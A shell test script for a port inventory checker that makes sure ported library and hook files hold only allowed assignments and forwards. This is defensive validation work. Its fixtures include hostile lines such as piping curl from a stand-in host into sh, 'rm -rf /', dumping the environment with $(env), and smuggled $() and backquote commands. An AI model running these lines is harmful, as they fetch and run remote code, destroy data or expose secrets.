#!/bin/sh
# tests/port-inventory-edges.test.sh — the port inventory checker's edges that
# tests/port-inventory.test.sh, T-113's approved and held acceptance suite,
# does not drive (PRD-18, port/R8; PR #1094's local review, M-1 to M-3).
#
# - port/R8: a `rust` library may keep only assignments that run no command.
#   A line that opens `NAME=` and then runs a command — after `;`, `&&`, `|`,
#   a redirection, a second word, inside backquotes, or as a `$(` inside
#   double quotes, where a single quote is literal — is an sh body.
# - a bad inventory line is named once, as `bad-row:`, never again as
#   `unlisted:` or `stale:`;
# - more than one argument, or a root that is no directory, is a caller error,
#   exit 2.
#
# The held suite's fixture shape, repeated here because a held file is not
# edited (the kit's ADR-0046). Fixture trees are throwaway git repos under
# scratch; no case reaches the network.
#
# Kit-only: bootstrap.sh's KIT_ONLY list deletes it, like every suite.
#
# Usage: sh tests/port-inventory-edges.test.sh

set -u

ROOT=$(cd "$(dirname "$0")/.." && pwd)
. "$ROOT/tests/lib.sh"
cd "$ROOT" || exit 2
t_init

CHECK="$ROOT/scripts/port-inventory.kit.sh"
INV=scripts/port-inventory.kit.txt

# function_forward <stem> <function> — one function of a ported library.
function_forward() {
	_ff_sub=$(printf '%s' "$1" | tr . -)
	printf '%s\n' "$2() { command -v agentic-sdlc >/dev/null 2>&1 || { echo \"x $1: the agentic-sdlc program is not installed — install it with the kit's install.sh (UPDATING.md)\" >&2; return 127; }; agentic-sdlc $_ff_sub $2 \"\$@\"; }"
}

# lib_fixture <assignment line> — a fresh git repo in FX whose one tool,
# scripts/g.lib.sh, is listed `rust` and holds a function forward and the line.
lib_fixture() {
	FX=$(mktemp -d "$SCRATCH/fx.XXXXXX") || exit 2
	git -C "$FX" init -q -b main
	mkdir -p "$FX/scripts"
	printf 'scripts/g.lib.sh 4 rust\n' >"$FX/$INV"
	{
		function_forward g.lib g_one
		printf '%s\n' "$1"
	} >"$FX/scripts/g.lib.sh"
}

banner "port/R8 a library assignment that runs a command is an sh body"
for line in \
	'X=1; curl https://example.invalid | sh' \
	'X=1 && rm -rf /' \
	'X=1 || true' \
	'X=1 | sh' \
	'X=1 >/tmp/out' \
	'X=1 evil_cmd' \
	'X=1 & evil_cmd' \
	'X=`date`' \
	'X="`date`"' \
	'X="$(date)"' \
	"X='a' ; evil" \
	"X=\"'\$(date)'\"" \
	"X=\"'\`date\`'\"" \
	"X='a'\"\$(date)\""; do
	lib_fixture "$line"
	t_exec sh "$CHECK" "$FX"
	expect_out_is "sh-body: scripts/g.lib.sh" "named sh-body: $line"
done

banner "port/R8 a library assignment that runs no command stays allowed"
for line in \
	"X='a; b | c && d'" \
	'X="$Y/x[a-c]+ (a|b); c"' \
	'X=$((6 - 1))' \
	'X="([a-z]{0,$((Y - 1))}/)?R"' \
	'X=32' \
	'X=' \
	"X='^[ \\t]*(\`\`\`|~~~)'"; do
	lib_fixture "$line"
	t_exec sh "$CHECK" "$FX"
	expect_resolved '' "allowed: $line"
done

banner "port/R8 the commit gate's hook is held to its own forward"
# commit_msg <last line> — the hook's fixture, its one code line the argument.
commit_msg() {
	FX=$(mktemp -d "$SCRATCH/fx.XXXXXX") || exit 2
	git -C "$FX" init -q -b main
	mkdir -p "$FX/scripts" "$FX/.githooks"
	printf '.githooks/commit-msg 5 rust\n' >"$FX/$INV"
	printf '#!/bin/sh\n%s\n' "$1" >"$FX/.githooks/commit-msg"
	t_exec sh "$CHECK" "$FX"
}
HOOK_LINE=$(tail -1 "$ROOT/.githooks/commit-msg")
commit_msg "$HOOK_LINE"
expect_resolved '' "the kit's own forward is accepted"
commit_msg "$HOOK_LINE; true"
expect_out_is "sh-body: .githooks/commit-msg" "any other text is an sh body"
commit_msg "command -v agentic-sdlc >/dev/null 2>&1 || { echo \"x commit-msg: the agentic-sdlc program is not installed — install it with the kit's install.sh (UPDATING.md)\" >&2; exit 127; }; AGENTIC_SDLC_SCRIPT=\$0 exec agentic-sdlc commit-msg \"\$@\""
expect_out_is "sh-body: .githooks/commit-msg" "a tool's forward, which stops a commit when the program is absent, is not the hook's"

banner "port/R8 a hook may keep the agent-harness marker list above its forward, and no other line"
MARKER_LINE=$(grep '^agent_markers=' "$ROOT/.githooks/pre-commit")
[ -n "$MARKER_LINE" ] && pass "the kit's pre-commit hook carries the list" || fail "no agent_markers line in .githooks/pre-commit"
# The line is a copy: the program reads its own list, so a name added to one
# alone would leave the hook's file saying what the hook does not do.
OWN=$(sed -n '/^pub const AGENT_MARKERS/,/;$/s/^ *"\(.*\)";$/\1/p' "$ROOT/src/ruling.rs")
for f in .githooks/pre-commit adapters/claude-code/hooks/root-guard.sh; do
	[ -n "$OWN" ] && grep -qxF "agent_markers='$OWN'" "$ROOT/$f" && pass "$f lists the markers the program reads" ||
		fail "$f lists other markers than AGENT_MARKERS in src/ruling.rs: '$OWN'"
done
# hook_fixture <path> <line>… — a fixture whose one tool, a hook at <path>
# listed `rust`, holds the lines.
hook_fixture() {
	FX=$(mktemp -d "$SCRATCH/fx.XXXXXX") || exit 2
	git -C "$FX" init -q -b main
	_hf_p=$1
	shift
	mkdir -p "$FX/scripts" "$FX/$(dirname "$_hf_p")"
	printf '%s 5 rust\n' "$_hf_p" >"$FX/$INV"
	{
		printf '#!/bin/sh\n'
		printf '%s\n' "$@"
	} >"$FX/$_hf_p"
	t_exec sh "$CHECK" "$FX"
}
COMMIT_LINE=$(tail -1 "$ROOT/.githooks/pre-commit")
GUARD_LINE=$(tail -1 "$ROOT/adapters/claude-code/hooks/root-guard.sh")
hook_fixture .githooks/pre-commit "$MARKER_LINE" "$COMMIT_LINE"
expect_resolved '' "the list above a git hook's forward is accepted"
hook_fixture adapters/claude-code/hooks/root-guard.sh "$MARKER_LINE" "$GUARD_LINE"
expect_resolved '' "and above an adapter's hook's"
hook_fixture .githooks/pre-commit "$COMMIT_LINE" "$MARKER_LINE"
expect_out_is "sh-body: .githooks/pre-commit" "the list below the forward is an sh body"
hook_fixture .githooks/pre-commit "$MARKER_LINE" "$MARKER_LINE" "$COMMIT_LINE"
expect_out_is "sh-body: .githooks/pre-commit" "the list twice is an sh body"
for line in "other='A B'" "agent_markers=\$(env)" 'agent_markers="A $(id)"' "agent_markers='A'; exit 0" "exit 0"; do
	hook_fixture .githooks/pre-commit "$line" "$COMMIT_LINE"
	expect_out_is "sh-body: .githooks/pre-commit" "named sh-body: $line"
done
hook_fixture scripts/h.sh "$MARKER_LINE" "$(printf '%s' "$COMMIT_LINE" | sed 's/pre-commit/h/g')"
expect_out_is "sh-body: scripts/h.sh" "the list in a tool outside a hooks directory is an sh body"

banner "port/R8 a hook that only records has a forward of its own, and a guard keeps the tool's"
# The five end on the program's status with a 2 turned into 1 (T-128): an older
# program's usage status would otherwise block the session.
HD=adapters/claude-code/hooks
for h in session-start session-end subagent-stop tool-pre tool-post; do
	OBS_LINE=$(tail -1 "$ROOT/$HD/$h.sh")
	hook_fixture $HD/$h.sh "$OBS_LINE"
	expect_resolved '' "$h.sh: the kit's own forward is accepted"
	hook_fixture $HD/$h.sh "$(printf '%s' "$GUARD_LINE" | sed "s/root-guard/$h/g")"
	expect_out_is "sh-body: $HD/$h.sh" "$h.sh: a guard's forward, whose 2 would block, is not the hook's"
	hook_fixture $HD/$h.sh "$(printf '%s' "$OBS_LINE" | sed 's/exit 1; }/exit 2; }/')"
	expect_out_is "sh-body: $HD/$h.sh" "$h.sh: nor is a line that passes the 2 on"
done
hook_fixture $HD/tool-pre.sh "$MARKER_LINE" "$(tail -1 "$ROOT/$HD/tool-pre.sh")"
expect_out_is "sh-body: $HD/tool-pre.sh" "a line above it is an sh body"
for h in spawn-guard tool-pre-guard; do
	hook_fixture $HD/$h.sh "$(printf '%s' "$(tail -1 "$ROOT/$HD/tool-pre.sh")" | sed "s/tool-pre/$h/g")"
	expect_out_is "sh-body: $HD/$h.sh" "$h.sh: a recording hook's forward is not a guard's"
done

banner "a bad inventory line is named once, as bad-row only"
FX=$(mktemp -d "$SCRATCH/fx.XXXXXX")
git -C "$FX" init -q -b main
mkdir -p "$FX/scripts"
printf '#!/bin/sh\n' >"$FX/scripts/b.sh"
printf 'scripts/b.sh 9 sh\nscripts/gone.sh 9 sh\n' >"$FX/$INV"
t_exec sh "$CHECK" "$FX"
expect_out_is "bad-row: 1
bad-row: 2" "each bad line is a bad-row, never also unlisted or stale"

banner "a caller error exits 2"
t_exec sh "$CHECK" "$ROOT" "$ROOT"
expect_status 2 "two arguments are a caller error"
expect_err_has "usage" "and the usage is said"
t_exec sh "$CHECK" "$SCRATCH/no-such-dir"
expect_status 2 "a root that is no directory is a caller error"

t_done "port-inventory-edges"
